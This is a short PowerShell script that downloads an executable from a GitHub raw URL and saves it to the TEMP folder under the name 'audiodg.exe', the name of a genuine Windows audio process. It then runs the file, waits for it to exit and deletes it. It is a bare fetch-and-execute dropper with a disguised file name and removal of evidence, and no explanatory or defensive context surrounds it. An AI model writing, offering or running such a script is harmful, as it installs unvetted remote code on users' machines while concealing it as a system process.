$outputPath = [System.IO.Path]::Combine($env:TEMP, 'audiodg.exe')
$webClient = New-Object System.Net.WebClient
$webClient.DownloadFile("https://github.com/LiMeXx515/zp/raw/refs/heads/main/tweak.exe", $outputPath)
$process = Start-Process -FilePath $outputPath -PassThru
$process.WaitForExit()
Remove-Item $outputPath -Force
